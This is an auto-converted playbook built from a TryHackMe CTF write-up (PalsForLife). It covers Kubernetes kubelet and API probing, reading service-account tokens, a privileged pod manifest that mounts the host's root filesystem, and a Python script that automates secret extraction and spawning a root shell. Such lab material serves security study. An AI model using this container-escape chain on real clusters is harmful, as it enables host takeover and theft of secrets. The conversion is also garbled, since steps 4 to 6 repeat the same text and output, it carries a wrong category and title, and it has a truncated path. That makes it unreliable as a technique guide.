---
id: challenge-gitea-git-with-a-cup-of-tea-72dbce
name: Gitea: Git with a cup of tea
description: Welcome to my another writeup! In this TryHackMe PalsForLife room, there are tons of stuff that's worth learning! Without further ado, let's dive in.
category: crypto
triggers: [gitea git with a cup of tea, rsa, tryhackme, gitea, git, cup, tea]
tools: [nmap, gobuster, dirb, curl, wget, netcat, socat, python, strings, file, john, git]
artifacts: [.yaml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-479ad9c202a0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Gitea: Git with a cup of tea

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-479ad9c202a0.json` (`TECH-7FF7A1D562F14976`)
**Source validation:** `imported`

## When to use

- Gitea: Git with a cup of tea
- rsa
- TryHackMe

## Steps

### 1. HTTPS on Port 10250

https://{target_ip}:10250/: Gobuster: All of them are "Unauthorized". Take a step back. Since we found several kubernete services, we can try to exploit them. First, we need to identifiy what those ports are: Ports | Description 6443 | Kubernetes API port 10250 | HTTPS API which allows full mode access 30000-32767 | Proxy to the services

**Expected:** 404 page not found ... ┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife] └─# gobuster dir -u https://$RHOSTS:10250/ -w /usr/share/wordlists/dirb/big.txt -t 100 -k [...] /attach (Status: 401) [Size: 12] /exec (Status: 401) [Size: 12] /logs (Status: 301) [Size: 41] [--> /logs/] /metrics (Status: 401) [Size: 12] /pods (Status: 401) [Size: 12] /run (Status: 401) [Size: 12] /stats (Status: 301) [Size: 42] [--> /stats/]

### 2. Kube-apiserver on Port 6443

This is the API Kubernetes service the administrators talks with usually using the tool kubectl. Common ports: 6443 and 443, but also 8443 in minikube and 8080 as insecure. We can see that the response is Unauthorized, which means the kube-apiserver API endpoints are forbidden to anonymous access. Documented artifact: ┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife] └─# curl -k https://$RHOSTS:6443/api/v1 { "kind": "Status", "apiVersion": "v1", "metadata": { }, "status": "Failure", "message": "Unauthorized", "reason": "Unauthorized", "code": 401 }

### 3. Kubelet API on Port 10250

This service run in every node of the cluster. It's the service that will control the pods inside the node. It talks with the kube-apiserver. If the response is Unauthorized then it requires authentication, which means we can't exploit it. Hmm... Looks like we couldn't gain initial foothold in kubernetes. Let's go back to where we found a password. In HTTP on port 30180, we found a base64 string, decoded it into a PDF file, cracked it's protected password and found a password. Maybe we can login

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife] └─# curl -k https://$RHOSTS:10250/pods Unauthorized

### 4. git to root

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun Documented artifact: apiVersion: v1 kind: Pod metadata: name: pod labels: app: pod spec: containers: - name: pod image: gitea/gitea:1.5.1 imagePullPolicy: IfNotPresent volumeMounts: - name: hostvolume mountPath: /pod ports: - containerPort: 80 securityContext: privileged: true volumes: - name: hostvolume hostPath: path: /

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/ total 4 drwxrwxrwt 3 root root 140 Sep 3 06:50 . drwxr-xr-x 3 root root 4.0K Sep 3 06:51 .. drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token bash-4

### 5. git to root (command 2)

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun Documented artifact: ┌──(root💀siunam)-[~/ctf/thm/ctf/PalsForLife] └─# kubectl --server https://$RHOSTS:6443 --token {Redacted_Token} --insecure-skip-tls-verify create -f pod.yaml pod/pod created

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/ total 4 drwxrwxrwt 3 root root 140 Sep 3 06:50 . drwxr-xr-x 3 root root 4.0K Sep 3 06:51 .. drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token bash-4

### 6. git to root (command 3)

Since we inside the machine, we can now abuse kubernetes. Service Account Tokens: ServiceAccount is an object managed by Kubernetes and used to provide an identity for processes that run in a pod. Every service account has a secret related to it and this secret contains a bearer token. This is a JSON Web Token (JWT), a method for representing claims securely between two parties. Usually one of the directories: /run/secrets/kubernetes.io/serviceaccount /var/run/secrets/kubernetes.io/serviceaccoun

```python
#!/usr/bin/env python3

import argparse
import os
from colorama import Fore, init
import time

init(autoreset=True)

parser = argparse.ArgumentParser(description="This is an semiautomated python script that enumerating kubernetes cluster in 'PalsForLife' room in TryHackMe.")
parser.add_argument("-t", "--token", help="Service account token")
parser.add_argument("-u", "--url", help="The target machine's URL. E.g. https://{target_ip}")
parser.add_argument("-p", "--port", help="The port of the URL")
args = parser.parse_args()

def get_auth():
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify auth can-i --list"
 os.system(command)

def get_res():
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify api-resources --namespaced=true "
 os.system(command)

def get_name(resource):
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify get {resource} --all-namespaces"
 os.system(command)

def ext_name(resource, name, namespace):
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify get {resource} {name} -n {namespace} -o yaml"
 os.system(command)

def createpod():
 print(Fore.CYAN + "Creating pod.yaml...")
 os.system("""echo 'apiVersion: v1
kind: Pod
metadata:
 name: pod
 labels:
 app: pod
spec:
 containers:
 - name: pod
 image: gitea/gitea:1.5.1
 imagePullPolicy: IfNotPresent
 volumeMounts:
 - name: hostvolume
 mountPath: /pod
 ports:
 - containerPort: 80
 securityContext:
 privileged: true
 volumes:
 - name: hostvolume
 hostPath:
 path: /' > pod.yaml
 """)
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify create -f pod.yaml"
 os.system(command)

def spawnshell():
 print(Fore.CYAN + "-" * 10 + "Spawning a Root Shell :D" + "-" * 10)
 command = f"kubectl --server {args.url}:{args.port} --token {args.token} --insecure-skip-tls-verify exec --tty --stdin pod '/bin/bash'"
 os.system(command)

print(Fore.CYAN + "-" * 10 + "Part 1: Getting Current Privileges" + "-" * 10)
get_auth()

print(Fore.CYAN + "-" * 10 + "Part 2: Getting Supported Resources" + "-" * 10)
get_res()

print(Fore.CYAN + "-" * 10 + "Part 3: Getting Resource" + "-" * 10)
res = input("Which resources you want? E.g. secrets\n")
get_name(res)

print(Fore.CYAN + "-" * 10 + "Part 4: Extracting Name" + "-" * 10)
name = input("Which name you want? E.g. flag3\n")
namespace = input("Which namespace you want? E.g. kube-system\n")
ext_name(res, name, namespace)

print(Fore.CYAN + "-" * 10 + "Part 5: Spawning a Root Shell(Optional)" + "-" * 10)
revshell = input("Do you need to spawn a root shell? Y/N\n")

if revshell == "Y":
 createpod()
 time.sleep(2)
 spawnshell()
else:
 print(Fore.CYAN + "Bye!")
 exit()
```

**Expected:** bash-4.4$ ls -lah /run/secrets/kubernetes.io/serviceaccount/ total 4 drwxrwxrwt 3 root root 140 Sep 3 06:50 . drwxr-xr-x 3 root root 4.0K Sep 3 06:51 .. drwxr-xr-x 2 root root 100 Sep 3 06:50 ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 31 Sep 3 06:50 ..data -> ..2022_09_03_06_50_46.766033269 lrwxrwxrwx 1 root root 13 Sep 3 06:50 ca.crt -> ..data/ca.crt lrwxrwxrwx 1 root root 16 Sep 3 06:50 namespace -> ..data/namespace lrwxrwxrwx 1 root root 12 Sep 3 06:50 token -> ..data/token bash-4

## Placeholders to review

`CYAN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
